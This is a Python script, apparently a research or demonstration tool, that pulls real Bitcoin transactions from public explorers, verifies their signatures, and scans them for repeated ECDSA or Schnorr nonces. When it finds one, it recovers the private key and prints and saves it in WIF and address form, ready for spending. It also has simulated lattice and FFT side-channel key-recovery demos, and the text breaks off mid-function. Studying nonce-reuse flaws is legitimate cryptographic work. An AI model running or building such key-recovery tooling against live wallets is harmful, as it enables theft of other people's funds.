#!/usr/bin/env python3
"""
btc-testing-script.py - pull real Bitcoin signatures from a txid and run the
leaky-nonce demos on them.

    python btc-testing-script.py <txid> [<txid> ...] [options]
    python btc-testing-script.py --address <addr> --max-txs 200   # scan a history (capped)
    python btc-testing-script.py --file tx.json <txid>            # offline (saved esplora JSON)

What it does
------------
For each transaction input it extracts the real ECDSA signature (r, s), the
signer's public key, and - the hard part - recomputes the exact message hash z
that was signed (BIP143 for SegWit v0, legacy algorithm for P2PKH), then checks
that the signature verifies, so you can trust the (pubkey, z, r, s) it reports.

Demos (--demo):
  reuse    [REAL]  Scan every collected signature for a repeated nonce (same r
                   under the same pubkey). If found, it recovers the key KEY-FIRST
                   - pulling d straight from the two signatures with the nonce
                   eliminated, d = (s2*z1 - s1*z2)/(r*(s1-s2)) - then DETERMINES
                   the nonce from the recovered key and checks it against textbook
                   RFC 6979 to diagnose the cause (fault vs broken RNG). Prints
                   WIF/address. This is the only attack that works on genuine
                   on-chain data - it has drained real wallets (Android 2013, etc.).
  lattice  [SIM]   The deterministic, NO-FAULT case: a throwaway key signs this
                   tx's message hashes with CORRECT RFC 6979 (no reuse, no bias),
                   but a side channel leaks the top l bits of each nonce. Recovers
                   the key KEY-FIRST from the leak, then regenerates the nonce from
                   the key via RFC 6979 to prove it. (Real on-chain sigs aren't
                   leaked, so this is a what-if; the lattice can't touch clean ones.)
  fft      [SIM]   Same 1-bit-leak setup where the lattice fails and Bleichenbacher's
                   FFT takes over: run per small subgroup (q = 977, ...), each FFT
                   exposes d mod q as the spectral peak, CRT reassembles the full
                   secp256k1 key, then the nonce is derived via RFC 6979 and the key
                   is tested against the public key. Real 1-bit secp256k1 = LadderLeak.
  all              reuse + both simulations.

APIs (--api): a name or a full esplora base URL. Named: blockstream, mempool,
blockstream-testnet, mempool-testnet, mempool-signet. Mainnet names auto-fail-over
to the other mainnet explorer if one is down; pass any esplora-compatible URL too.

Supports P2PKH, native P2WPKH, and P2TR key-path (Taproot/Schnorr) inputs with
SIGHASH_ALL/DEFAULT (the common case). Taproot uses Schnorr (BIP340): its
signatures are extracted, the BIP341 sighash is recomputed and verified, and the
reuse demo recovers a key from a repeated Schnorr nonce via d=(s1-s2)/(e1-e2).
P2SH/multisig and Taproot script-path spends are reported and skipped.

Dependencies: stdlib only for fetch/extract/reuse; the lattice sim also needs
fpylll (pip install fpylll). numpy for the fft sim.

Whenever a demo recovers a key, the private key (hex/decimal/WIF), public key
(compressed/uncompressed/x-only), derived addresses, and the recovered nonce
are appended to --out (default: recovered_keys.json).
"""
import math
import sys, json, argparse, hashlib, hmac, urllib.request, random, time, struct
import numpy as np

def _fpylll():
    """Lazy import so fetch/extract/reuse/fft work without fpylll installed."""
    try:
        from fpylll import IntegerMatrix, LLL, BKZ
        return IntegerMatrix, LLL, BKZ
    except ImportError:
        return None

# ------------------------------------------------------------------ secp256k1
Pc=0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
N =0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
Gx=0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
Gy=0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8
def inv(x,m): return pow(x,-1,m)
def padd(A,B):
    if A is None: return B
    if B is None: return A
    x1,y1=A; x2,y2=B
    if x1==x2 and (y1+y2)%Pc==0: return None
    l=(3*x1*x1)*inv(2*y1,Pc)%Pc if A==B else (y2-y1)*inv((x2-x1)%Pc,Pc)%Pc
    x3=(l*l-x1-x2)%Pc; return (x3,(l*(x1-x3)-y1)%Pc)
def pmul(k,A):
    R=None;Q=A
    while k>0:
        if k&1:R=padd(R,Q)
        Q=padd(Q,Q);k>>=1
    return R
G=(Gx,Gy)
def rfc6979(x, z):            # textbook RFC 6979 nonce (to diagnose the reuse's cause)
    xo=x.to_bytes(32,'big'); zo=(z%N).to_bytes(32,'big')
    V=b'\x01'*32; K=b'\x00'*32
    K=hmac.new(K,V+b'\x00'+xo+zo,hashlib.sha256).digest(); V=hmac.new(K,V,hashlib.sha256).digest()
    K=hmac.new(K,V+b'\x01'+xo+zo,hashlib.sha256).digest(); V=hmac.new(K,V,hashlib.sha256).digest()
    while True:
        V=hmac.new(K,V,hashlib.sha256).digest(); k=int.from_bytes(V,'big')
        if 1<=k<N: return k
        K=hmac.new(K,V+b'\x00',hashlib.sha256).digest(); V=hmac.new(K,V,hashlib.sha256).digest()
def rfc6979_q(x, z, q):       # RFC 6979 for an arbitrary order q (used by the subgroup FFT demo)
    qlen=q.bit_length(); rl=(qlen+7)//8
    def b2i(b): v=int.from_bytes(b,'big'); l=len(b)*8; return v>>(l-qlen) if l>qlen else v
    # bits2octets(h1): z arrives already reduced mod q from the demos, but accept a
    # full-length hash too. (The old code encoded z into rl bytes FIRST, then kept the
    # top qlen bits of that short encoding - silently collapsing z to z>>(8*rl-qlen),
    # i.e. only ~16 distinct nonce inputs for q~2^10. That bug masked the no-leak control.)
    z1=z>>(z.bit_length()-qlen) if z.bit_length()>qlen else z
    if z1>=q: z1-=q
    zo=z1.to_bytes(rl,'big'); xo=x.to_bytes(rl,'big')
    V=b'\x01'*32; K=b'\x00'*32
    K=hmac.new(K,V+b'\x00'+xo+zo,hashlib.sha256).digest(); V=hmac.new(K,V,hashlib.sha256).digest()
    K=hmac.new(K,V+b'\x01'+xo+zo,hashlib.sha256).digest(); V=hmac.new(K,V,hashlib.sha256).digest()
    while True:
        T=b''
        while len(T)*8<qlen: V=hmac.new(K,V,hashlib.sha256).digest(); T+=V
        k=b2i(T)
        if 1<=k<q: return k
        K=hmac.new(K,V+b'\x00',hashlib.sha256).digest(); V=hmac.new(K,V,hashlib.sha256).digest()
def decompress(pub):
    if pub[0]==4: return (int.from_bytes(pub[1:33],'big'),int.from_bytes(pub[33:65],'big'))
    x=int.from_bytes(pub[1:33],'big'); y=pow((x*x*x+7)%Pc,(Pc+1)//4,Pc)
    if (y&1)!=(pub[0]&1): y=Pc-y
    return (x,y)
def verify(pub,z,r,s):
    try: Q=decompress(pub)
    except Exception: return False
    if not(1<=r<N and 1<=s<N): return False
    w=inv(s,N); R=padd(pmul(z*w%N,G),pmul(r*w%N,Q))
    return R is not None and R[0]%N==r

# --------------------------------------------------------------- Schnorr / BIP340 (taproot)
def tagged_hash(tag, msg):
    t=hashlib.sha256(tag.encode()).digest()
    return hashlib.sha256(t+t+msg).digest()
def lift_x(x):                                   # even-y point with affine x (BIP340)
    if not (0<=x<Pc): return None
    y2=(x*x*x+7)%Pc; y=pow(y2,(Pc+1)//4,Pc)
    if (y*y)%Pc!=y2: return None
    return (x, y if y%2==0 else Pc-y)
def bip340_challenge(r, px, msg):                # e = H(r || P || m) mod n
    return int.from_bytes(tagged_hash("BIP0340/challenge", r.to_bytes(32,'big')+px+msg),'big')%N
def schnorr_verify(px, msg, r, s):
    """BIP340. px: 32-byte x-only pubkey; msg: 32-byte message (the taproot
    sighash); (r,s) the two signature halves as ints. R = s*G - e*P."""
    if r>=Pc or s>=N: return False
    P=lift_x(int.from_bytes(px,'big'))
    if P is None: return False
    e=bip340_challenge(r, px, msg)
    R=padd(pmul(s,G), pmul((N-e)%N, P))
    return R is not None and R[1]%2==0 and R[0]==r

# --------------------------------------------------------------- RIPEMD-160
# hashlib exposes ripemd160 only when OpenSSL's legacy provider is loaded; on
# OpenSSL 3 (common now) it's gone, so we carry a verified pure-Python fallback
# and use it transparently. Needed for hash160 (P2PKH/P2WPKH addresses).
_RMD_RL=[0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,7,4,13,1,10,6,15,3,12,0,9,5,2,14,11,8,
         3,10,14,4,9,15,8,1,2,7,0,6,13,11,5,12,1,9,11,10,0,8,12,4,13,3,7,15,14,5,6,2,
         4,0,5,9,7,12,2,10,14,1,3,8,11,6,15,13]
_RMD_RR=[5,14,7,0,9,2,11,4,13,6,15,8,1,10,3,12,6,11,3,7,0,13,5,10,14,15,8,12,4,9,1,2,
         15,5,1,3,7,14,6,9,11,8,12,2,10,0,4,13,8,6,4,1,3,11,15,0,5,12,2,13,9,7,10,14,
         12,15,10,4,1,5,8,7,6,2,13,14,0,3,9,11]
_RMD_SL=[11,14,15,12,5,8,7,9,11,13,14,15,6,7,9,8,7,6,8,13,11,9,7,15,7,12,15,9,11,7,13,12,
         11,13,6,7,14,9,13,15,14,8,13,6,5,12,7,5,11,12,14,15,14,15,9,8,9,14,5,6,8,6,5,12,
         9,15,5,11,6,8,13,12,5,12,13,14,11,8,5,6]
_RMD_SR=[8,9,9,11,13,15,15,5,7,7,8,11,14,14,12,6,9,13,15,7,12,8,9,11,7,7,12,7,6,15,13,11,
         9,7,15,11,8,6,6,14,12,13,5,14,13,13,7,5,15,5,8,11,14,14,6,14,6,9,12,9,12,5,15,8,
         8,5,12,9,12,5,14,6,8,13,6,5,15,13,11,11]
_RMD_KL=[0x00000000,0x5a827999,0x6ed9eba1,0x8f1bbcdc,0xa953fd4e]
_RMD_KR=[0x50a28be6,0x5c4dd124,0x6d703ef3,0x7a6d76e9,0x00000000]
_M32=0xffffffff
def _rmd_rol(x,n): return ((x<<n)|(x>>(32-n)))&_M32
def _rmd_f(j,x,y,z):
    if j<16: return x^y^z
    if j<32: return (x&y)|(~x&_M32&z)
    if j<48: return (x|(~y&_M32))^z
    if j<64: return (x&z)|(y&~z&_M32)
    return x^(y|(~z&_M32))
def _ripemd160_pure(msg):
    h0,h1,h2,h3,h4=0x67452301,0xefcdab89,0x98badcfe,0x10325476,0xc3d2e1f0
    ml=len(msg)*8; msg=msg+b'\x80'
    while len(msg)%64!=56: msg+=b'\x00'
    msg+=struct.pack('<Q', ml & 0xffffffffffffffff)
    for off in range(0,len(msg),64):
        X=struct.unpack('<16L', msg[off:off+64])
        A,B,C,D,E=h0,h1,h2,h3,h4; Ap,Bp,Cp,Dp,Ep=h0,h1,h2,h3,h4
        for j in range(80):
            rnd=j//16
            T=(_rmd_rol((A+_rmd_f(j,B,C,D)+X[_RMD_RL[j]]+_RMD_KL[rnd])&_M32,_RMD_SL[j])+E)&_M32
            A=E;E=D;D=_rmd_rol(C,10);C=B;B=T
            Tp=(_rmd_rol((Ap+_rmd_f(79-j,Bp,Cp,Dp)+X[_RMD_RR[j]]+_RMD_KR[rnd])&_M32,_RMD_SR[j])+Ep)&_M32
            Ap=Ep;Ep=Dp;Dp=_rmd_rol(Cp,10);Cp=Bp;Bp=Tp
        T=(h1+C+Dp)&_M32
        h1=(h2+D+Ep)&_M32; h2=(h3+E+Ap)&_M32; h3=(h4+A+Bp)&_M32; h4=(h0+B+Cp)&_M32; h0=T
    return struct.pack('<5L', h0,h1,h2,h3,h4)
def ripemd160(b):
    try: return hashlib.new("ripemd160", b).digest()
    except (ValueError, TypeError): return _ripemd160_pure(b)

# --------------------------------------------------------------- tx serialization
def dsha(b): return hashlib.sha256(hashlib.sha256(b).digest()).digest()
def le(n,l): return n.to_bytes(l,'little')
def vint(n):
    if n<0xfd: return bytes([n])
    if n<=0xffff: return b'\xfd'+le(n,2)
    if n<=0xffffffff: return b'\xfe'+le(n,4)
    return b'\xff'+le(n,8)
def vlen(b): return vint(len(b))+b

def sighash_segwit_v0(version,ins,outs,locktime,idx,scriptCode,amount,ht):
    hp=dsha(b''.join(i[0]+le(i[1],4) for i in ins))
    hs=dsha(b''.join(le(i[2],4) for i in ins))
    ho=dsha(b''.join(le(o[0],8)+vlen(o[1]) for o in outs))
    ti=ins[idx]
    pre=le(version,4)+hp+hs+ti[0]+le(ti[1],4)+vlen(scriptCode)+le(amount,8)+le(ti[2],4)+ho+le(locktime,4)+le(ht,4)
    return int.from_bytes(dsha(pre),'big')
def sighash_legacy(version,ins,outs,locktime,idx,scriptCode,ht):
    s=le(version,4)+vint(len(ins))
    for j,(txid,vout,seq) in enumerate(ins):
        s+=txid+le(vout,4)+(vlen(scriptCode) if j==idx else b'\x00')+le(seq,4)
    s+=vint(len(outs))
    for val,spk in outs: s+=le(val,8)+vlen(spk)
    s+=le(locktime,4)+le(ht,4)
    return int.from_bytes(dsha(s),'big')
def sighash_taproot(version, ins_full, outs, locktime, idx, ht):
    """BIP341 key-path sighash (ext_flag=0, no annex). Returns the 32-byte
    TapSighash. ins_full=[(outpoint36, amount, scriptpubkey, sequence)]; needs
    EVERY input's prevout amount+scriptpubkey (taproot commits to them all)."""
    sha=lambda b: hashlib.sha256(b).digest()
    anyonecanpay=ht & 0x80; out_type=ht & 0x03
    m=bytes([ht])+le(version,4)+le(locktime,4)
    if not anyonecanpay:
        m+=sha(b''.join(i[0] for i in ins_full))             # sha_prevouts
        m+=sha(b''.join(le(i[1],8) for i in ins_full))       # sha_amounts
        m+=sha(b''.join(vlen(i[2]) for i in ins_full))       # sha_scriptpubkeys
        m+=sha(b''.join(le(i[3],4) for i in ins_full))       # sha_sequences
    if out_type not in (0x02,0x03):                          # not NONE/SINGLE -> all outputs
        m+=sha(b''.join(le(o[0],8)+vlen(o[1]) for o in outs))
    m+=b'\x00'                                               # spend_type: ext_flag=0, no annex
    if anyonecanpay:
        i=ins_full[idx]; m+=i[0]+le(i[1],8)+vlen(i[2])+le(i[3],4)
    else:
        m+=le(idx,4)
    if out_type==0x03 and idx<len(outs):                     # SIGHASH_SINGLE
        m+=sha(le(outs[idx][0],8)+vlen(outs[idx][1]))
    return tagged_hash("TapSighash", b'\x00'+m)

def der_parse(sig):
    ht=sig[-1]; b=sig[:-1]
    if b[0]!=0x30: raise ValueError("bad DER")
    i=2; r_len=b[i+1]; r=int.from_bytes(b[i+2:i+2+r_len],'big'); i=i+2+r_len
    s_len=b[i+1]; s=int.from_bytes(b[i+2:i+2+s_len],'big')
    return r,s,ht
def script_pushes(script):
    i=0; out=[]
    while i<len(script):
        op=script[i]; i+=1
        if op<0x4c: n=op
        elif op==0x4c: n=script[i]; i+=1
        elif op==0x4d: n=int.from_bytes(script[i:i+2],'little'); i+=2
        elif op==0x4e: n=int.from_bytes(script[i:i+4],'little'); i+=4
        else: continue
        out.append(script[i:i+n]); i+=n
    return out

# --------------------------------------------------------------- fetch + extract
# Esplora-compatible endpoints (same JSON schema -> drop-in). --api takes a name or a full URL.
ESPLORA_APIS = {
    "blockstream":         "https://blockstream.info/api",
    "mempool":             "https://mempool.space/api",
    "blockstream-testnet": "https://blockstream.info/testnet/api",
    "mempool-testnet":     "https://mempool.space/testnet/api",
    "mempool-signet":      "https://mempool.space/signet/api",
}
_MAINNET=["https://blockstream.info/api","https://mempool.space/api"]
def resolve_apis(arg):
    """Return an ordered list of API bases to try (primary + same-network fallbacks)."""
    base=ESPLORA_APIS.get(arg, arg)
    if not base.startswith("http"):
        raise SystemExit(f"--api '{arg}' not recognized; use a full URL or one of: "
                         + ", ".join(ESPLORA_APIS))
    bases=[base]
    if base in _MAINNET: bases += [b for b in _MAINNET if b!=base]   # auto-failover on mainnet
    return bases
def http_json(path, bases):
    err=None
    for b in bases:
        try: return json.loads(urllib.request.urlopen(b+path, timeout=20).read())
        except Exception as e: err=e
    raise err
def fetch_tx(txid, bases):
    return http_json(f"/tx/{txid}", bases)
def fetch_address_txids(addr, bases, limit=100, max_pages=40):
    # esplora paginates confirmed history by last-seen txid (~25/page)
    out=[]; last=None
    for _ in range(max_pages):
        page=http_json(f"/address/{addr}/txs" + (f"/chain/{last}" if last else ""), bases)
        if not page: break
        out+=[t['txid'] for t in page]; last=page[-1]['txid']
        if len(out)>=limit or len(page)<25: break
    return out[:limit]

def extract(tx):
    """Return list of signature records with verified message hash z."""
    version=tx['version']; locktime=tx['locktime']
    ins=[(bytes.fromhex(v['txid'])[::-1], v['vout'], v['sequence']) for v in tx['vin']]
    outs=[(o['value'], bytes.fromhex(o['scriptpubkey'])) for o in tx['vout']]
    # full inputs (outpoint, amount, prev scriptPubKey, sequence) - taproot sighash needs them all
    ins_full=[(bytes.fromhex(v['txid'])[::-1]+le(v['vout'],4), v['prevout']['value'],
               bytes.fromhex(v['prevout']['scriptpubkey']), v['sequence']) for v in tx['vin']]
    recs=[]
    for idx,v in enumerate(tx['vin']):
        pt=v['prevout']['scriptpubkey_type']
        rec={'txid':tx['txid'],'vin':idx,'type':pt}
        try:
            if pt=='v0_p2wpkh':
                wit=[bytes.fromhex(w) for w in v.get('witness',[])]
                sig,pub=wit[0],wit[1]; r,s,ht=der_parse(sig)
                if ht not in (1,): rec['note']=f'sighash 0x{ht:02x} (only ALL fully supported)'
                h160=hash160(pub)
                sc=b'\x76\xa9\x14'+h160+b'\x88\xac'
                z=sighash_segwit_v0(version,ins,outs,locktime,idx,sc,v['prevout']['value'],ht)
            elif pt=='p2pkh':
                pushes=script_pushes(bytes.fromhex(v['scriptsig']))
                sig,pub=pushes[0],pushes[1]; r,s,ht=der_parse(sig)
                if ht not in (1,): rec['note']=f'sighash 0x{ht:02x} (only ALL fully supported)'
                sc=bytes.fromhex(v['prevout']['scriptpubkey'])
                z=sighash_legacy(version,ins,outs,locktime,idx,sc,ht)
            elif pt=='v1_p2tr':
                wit=[bytes.fromhex(w) for w in v.get('witness',[])]
                if len(wit)>=2 and wit[-1][:1]==b'\x50': wit=wit[:-1]   # drop annex if present
                if len(wit)!=1:                                        # >1 item left -> script-path
                    rec['status']='skipped (taproot script-path spend)'; recs.append(rec); continue
                sig=wit[0]
                if   len(sig)==64: ht=0x00                             # SIGHASH_DEFAULT
                elif len(sig)==65: ht=sig[64]
                else: raise ValueError('bad schnorr sig length')
                if ht not in (0x00,0x01): rec['note']=f'sighash 0x{ht:02x} (only DEFAULT/ALL supported)'
                r=int.from_bytes(sig[0:32],'big'); s=int.from_bytes(sig[32:64],'big')
                px=bytes.fromhex(v['prevout']['scriptpubkey'])[2:34]   # OP_1 PUSH_32 <x-only key>
                zb=sighash_taproot(version,ins_full,outs,locktime,idx,ht)
                rec.update(scheme='schnorr', pubkey=px.hex(), r=r, s=s, z=int.from_bytes(zb,'big'),
                           hashtype=ht, verified=schnorr_verify(px,zb,r,s))
                recs.append(rec); continue
            else:
                rec['status']='skipped (unsupported script type)'; recs.append(rec); continue
            rec.update(scheme='ecdsa', pubkey=pub.hex(), r=r, s=s, z=z, hashtype=ht,
                       verified=verify(pub,z,r,s))
        except Exception as e:
            rec['status']='error: '+str(e)[:50]
        recs.append(rec)
    return recs

# ----------------------------------------------------------------------------
# secp256k1
# ----------------------------------------------------------------------------
P  = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
A, B_CURVE = 0, 7
Gx = 0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
Gy = 0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8
N  = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141  # group order

def inv(x, m): return pow(x, -1, m)

def padd(Pt, Qt):
    if Pt is None: return Qt
    if Qt is None: return Pt
    x1, y1 = Pt; x2, y2 = Qt
    if x1 == x2 and (y1 + y2) % P == 0: return None
    l = (3*x1*x1) * inv(2*y1, P) % P if Pt == Qt else (y2 - y1) * inv((x2 - x1) % P, P) % P
    x3 = (l*l - x1 - x2) % P
    return (x3, (l*(x1 - x3) - y1) % P)

def pmul(k, Pt):
    R = None; Q = Pt
    while k > 0:
        if k & 1: R = padd(R, Q)
        Q = padd(Q, Q); k >>= 1
    return R

G = (Gx, Gy)

# ----------------------------------------------------------------------------
# Bitcoin address + WIF encoding (so the recovered secret is visibly a real key)
# ----------------------------------------------------------------------------
_B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
def b58check(payload: bytes) -> str:
    chk = hashlib.sha256(hashlib.sha256(payload).digest()).digest()[:4]
    n = int.from_bytes(payload + chk, "big"); out = ""
    while n > 0: n, r = divmod(n, 58); out = _B58[r] + out
    return "1" * (len(payload + chk) - len((payload + chk).lstrip(b"\x00"))) + out

def wif(priv: int) -> str:                      # mainnet compressed WIF
    return b58check(b"\x80" + priv.to_bytes(32, "big") + b"\x01")

def compressed_pubkey(Q) -> bytes:
    x, y = Q
    return (b"\x02" if y % 2 == 0 else b"\x03") + x.to_bytes(32, "big")

def hash160(b: bytes) -> bytes:
    return ripemd160(hashlib.sha256(b).digest())   # falls back to the pure-Python RIPEMD-160 on OpenSSL 3

_CHARSET = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"
def _bech32_polymod(values):
    GEN = [0x3b6a57b2, 0x26508e6d, 0x1ea119fa, 0x3d4233dd, 0x2a1462b3]; chk = 1
    for v in values:
        b = chk >> 25; chk = (chk & 0x1ffffff) << 5 ^ v
        for i in range(5):
            chk ^= GEN[i] if (b >> i) & 1 else 0
    return chk
def _hrp_expand(hrp): return [ord(c) >> 5 for c in hrp] + [0] + [ord(c) & 31 for c in hrp]
def _convertbits(data, frm, to, pad=True):
    acc = 0; bits = 0; ret = []; maxv = (1 << to) - 1
    for b in data:
        acc = (acc << frm) | b; bits += frm
        while bits >= to: bits -= to; ret.append((acc >> bits) & maxv)
    if pad and bits: ret.append((acc << (to - bits)) & maxv)
    return ret
def _segwit_addr(witver, prog, hrp="bc") -> str:  # bech32 (v0) / bech32m (v1+)
    data = [witver] + _convertbits(prog, 8, 5)
    const = 0x2bc830a3 if witver >= 1 else 1       # bech32m for v1+, bech32 for v0
    chk = _bech32_polymod(_hrp_expand(hrp) + data + [0]*6) ^ const
    checksum = [(chk >> 5*(5-i)) & 31 for i in range(6)]
    return hrp + "1" + "".join(_CHARSET[d] for d in data + checksum)
def p2wpkh_address(Q, hrp="bc") -> str:          # native SegWit v0 (bc1q...)
    return _segwit_addr(0, hash160(compressed_pubkey(Q)), hrp)
def p2tr_address(px, hrp="bc") -> str:           # Taproot v1 (bc1p...); px = 32-byte x-only key
    return _segwit_addr(1, px if isinstance(px, (bytes, bytearray)) else bytes.fromhex(px), hrp)
def addr_p2pkh(pub_hex: str) -> str:             # legacy base58 P2PKH (1...)
    return b58check(b"\x00" + hash160(bytes.fromhex(pub_hex)))

# ----------------------------------------------------------------------------
# RFC 6979 deterministic nonce (exactly what a Bitcoin wallet generates)
# ----------------------------------------------------------------------------
def rfc6979_nonce(priv: int, z: int) -> int:
    xo = priv.to_bytes(32, "big")
    zo = (z % N).to_bytes(32, "big")            # bits2octets(h1) for a 256-bit order
    V = b"\x01" * 32; K = b"\x00" * 32
    K = hmac.new(K, V + b"\x00" + xo + zo, hashlib.sha256).digest(); V = hmac.new(K, V, hashlib.sha256).digest()
    K = hmac.new(K, V + b"\x01" + xo + zo, hashlib.sha256).digest(); V = hmac.new(K, V, hashlib.sha256).digest()
    while True:
        V = hmac.new(K, V, hashlib.sha256).digest()
        k = int.from_bytes(V, "big")
        if 1 <= k < N: return k
        K = hmac.new(K, V + b"\x00", hashlib.sha256).digest(); V = hmac.new(K, V, hashlib.sha256).digest()

def sign(priv: int, z: int):
    k = rfc6979_nonce(priv, z)
    r = pmul(k, G)[0] % N
    s = inv(k, N) * (z + r * priv) % N
    if s > N // 2: s = N - s                     # low-S (BIP 62 / Bitcoin policy)
    return r, s

# --------------------------------------------------------------- recovery log (JSON)
# Every demo that recovers a key appends one record here; main() writes the lot
# to --out (default recovered_keys.json).
RECOVERIES=[]

def key_formats(d):
    """Every common encoding of a secp256k1 private key + derived pubkey/addresses."""
    x,y=pmul(d,G)
    unc=b'\x04'+x.to_bytes(32,'big')+y.to_bytes(32,'big')
    comp=compressed_pubkey((x,y))
    return {
        'private_key':{'hex':'0x%064x'%d,'decimal':str(d),
                       'wif_compressed':wif(d),
                       'wif_uncompressed':b58check(b'\x80'+d.to_bytes(32,'big'))},
        'public_key':{'compressed_hex':comp.hex(),'uncompressed_hex':unc.hex(),
                      'x_only_hex':'%064x'%x},
        'addresses':{'p2pkh_uncompressed':b58check(b'\x00'+hash160(unc)),
                     'p2pkh_compressed':b58check(b'\x00'+hash160(comp)),
                     'p2wpkh':p2wpkh_address((x,y)),
                     'p2tr':p2tr_address(x.to_bytes(32,'big'))},
    }

def log_recovery(demo, d, k=None, note=None, **ctx):
    e={'demo':demo,'recovered_at':time.strftime('%Y-%m-%dT%H:%M:%SZ',time.gmtime())}
    e.update(key_formats(d))
    if k is not None: e['nonce']={'hex':'0x%064x'%k,'decimal':str(k)}
    if note: e['note']=note
    e['context']=ctx
    RECOVERIES.append(e)

# --------------------------------------------------------------- DEMO: nonce reuse (REAL)
def demo_reuse(recs):
    print("\n--- DEMO: nonce-reuse recovery, KEY-FIRST [REAL attack on on-chain data] ---")
    sigs=[r for r in recs if r.get('verified')]
    by_r={}
    for rec in sigs: by_r.setdefault((rec['pubkey'],rec['r']),[]).append(rec)
    hits=[v for v in by_r.values() if len(v)>=2 and len({x['z'] for x in v})>=2]
    if not hits:
        print(f"  scanned {len(sigs)} verified signatures across "
              f"{len({s['pubkey'] for s in sigs})} distinct keys - no repeated nonce found.")
        print("  (Expected: correct wallets use RFC 6979, so r never repeats. Reuse is a bug.)")
        return
    for grp in hits:
        a,b=grp[0],grp[1]; r=a['r']; z1,z2=a['z'],b['z']
        if a.get('scheme')=='schnorr':
            # Schnorr/BIP340 reuse: s = k + e*d  =>  d = (s1 - s2)/(e1 - e2)  (mod n)
            px=bytes.fromhex(a['pubkey']); P=lift_x(int(a['pubkey'],16))
            e1=bip340_challenge(r,px,z1.to_bytes(32,'big'))
            e2=bip340_challenge(r,px,z2.to_bytes(32,'big'))
            print(f"  REUSED NONCE on taproot key {a['pubkey'][:18]}...  (R repeats in "
                  f"{a['txid'][:12]}.. and {b['txid'][:12]}..)")
            if (e1-e2)%N==0:
                print("  (R repeats but challenges collide - cannot solve)"); continue
            d=((a['s']-b['s'])*inv((e1-e2)%N,N))%N
            if P is None or pmul(d,G)!=P:
                print("  (R repeats but key eqn inconsistent - different signer or script-path)"); continue
            print(f"  STEP 1  key pulled directly: d = (s1 - s2)/(e1 - e2)   [Schnorr/BIP340]")
            print(f"          >>> PRIVATE KEY (taproot output key): {hex(d)}")
            print(f"              WIF     : {wif(d)}")
            print(f"              address : {p2tr_address(px)}")
            k=(a['s']-e1*d)%N
            print(f"  STEP 2  nonce from key:  k = s1 - e1*d = {hex(k)[:20]}..")
            print(f"          reproduces the shared R: {pmul(k,G)[0]==r}")
            log_recovery('reuse', d, k=k,
                         note='Schnorr/BIP340 nonce reuse (taproot output key)',
                         txids=[a['txid'],b['txid']], vins=[a['vin'],b['vin']],
                         pubkey_xonly=a['pubkey'], r=hex(r))
            continue
        pub=bytes.fromhex(a['pubkey']); Q=decompress(pub)
        print(f"  REUSED NONCE on pubkey {a['pubkey'][:18]}...  (r repeats in "
              f"{a['txid'][:12]}.. and {b['txid'][:12]}..)")
        # STEP 1 - pull the key directly, nonce eliminated:
        #   d = (s2*z1 - s1*z2) / (r*(s1 - s2))   (mod n)
        # (try low-S sign combinations; verify against the on-chain pubkey)
        d=es1=None
        for s1 in (a['s'],N-a['s']):
            for s2 in (b['s'],N-b['s']):
                if (s1-s2)%N==0: continue
                cand=((s2*z1 - s1*z2)*inv(r*(s1-s2)%N,N))%N
                if pmul(cand,G)==Q: d,es1=cand,s1
        if d is None:
            print("  (r repeats but key eqn inconsistent - different signer or non-ALL sighash)")
            continue
        print(f"  STEP 1  key pulled directly: d = (s2*z1 - s1*z2)/(r*(s1-s2))")
        print(f"          >>> PRIVATE KEY: {hex(d)}")
        print(f"              WIF     : {wif(d)}")
        print(f"              address : {addr_p2pkh(a['pubkey'])}")
        # STEP 2 - determine the nonce FROM the recovered key
        k=inv(es1,N)*(z1 + r*d)%N
        print(f"  STEP 2  nonce from key:  k = s1^-1*(z1 + r*d) = {hex(k)[:20]}..")
        same_r = pmul(k,G)[0]%N==r
        is_rfc = (rfc6979(d,z1)==k)
        print(f"          reproduces the shared r: {same_r}")
        print(f"          matches textbook RFC 6979(d,z): {is_rfc}  -> cause: "
              + ("deterministic nonce + fault injection"
                 if is_rfc else "broken RNG (or RFC 6979 w/ extra entropy / low-R grinding)"))
        log_recovery('reuse', d, k=k,
                     note='ECDSA nonce reuse; cause: '+('RFC 6979 + fault injection'
                          if is_rfc else 'broken RNG / extra entropy / low-R grinding'),
                     txids=[a['txid'],b['txid']], vins=[a['vin'],b['vin']],
                     pubkey=a['pubkey'], r=hex(r),
                     z=['0x%064x'%z1,'0x%064x'%z2])

# --------------------------------------------------------------- DEMO: lattice (SIM)
def demo_lattice_sim(recs, ell=8, m=40):
    print("\n--- DEMO: HNP lattice, KEY-FIRST [deterministic RFC 6979, bit-leak, NO fault] ---")
    fl = _fpylll()
    if fl is None:
        print("  (needs fpylll: pip install fpylll)"); return
    IntegerMatrix, LLL, BKZ = fl
    ver=[r for r in recs if r.get('verified') and r.get('scheme','ecdsa')=='ecdsa']
    zs=[r['z'] for r in ver]
    while len(zs)<m: zs.append(int.from_bytes(hashlib.sha256(("pad%d"%len(zs)).encode()).digest(),'big')%N)
    zs=zs[:m]
    print(f"  The real nonces here are correct RFC 6979 - unbiased, so nothing to attack.")
    print(f"  What-if: a throwaway key signs these {m} message hashes with CORRECT RFC 6979")
    print(f"  (no fault, no reuse), but a timing side channel leaks the top {ell} bits of each")
    print(f"  nonce. Recover the key from the leak alone, then regenerate the nonce from it.")
    d=((ver[0]['z'] if ver else zs[0])%N) or 1; Q=pmul(d,G)
    w=256-ell; B=1<<w
    t=[];u=[]
    for z in zs:
        k=rfc6979(d,z)                           # genuine deterministic nonce (no fault, no bias)
